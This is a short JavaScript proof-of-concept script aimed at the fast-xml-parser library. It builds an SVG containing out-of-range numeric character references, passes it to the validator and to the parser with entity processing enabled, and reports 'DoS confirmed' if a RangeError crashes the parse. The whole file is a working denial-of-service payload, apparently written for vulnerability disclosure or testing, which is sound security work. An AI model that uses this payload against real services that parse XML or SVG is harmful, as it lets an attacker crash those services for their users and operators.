
const { XMLParser, XMLValidator } = require('fast-xml-parser');

const maliciousSvg = `
<svg xmlns="http://www.w3.org/2000/svg">
  <text>&#x110000;&#1114112;&#x99999999;</text>
</svg>
`;

console.log("Validating malicious SVG...");
try {
    const isValid = XMLValidator.validate(maliciousSvg);
    console.log("Validation result:", isValid);
} catch (e) {
    console.error("Validation crashed:", e);
}

console.log("\nParsing malicious SVG...");
const parser = new XMLParser({ processEntities: true });
try {
    const result = parser.parse(maliciousSvg);
    console.log("Parse result:", result);
} catch (e) {
    console.error("Parse crashed with error:", e);
    if (e instanceof RangeError) {
        console.log("SUCCESS: RangeError triggered (DoS confirmed)");
    }
}
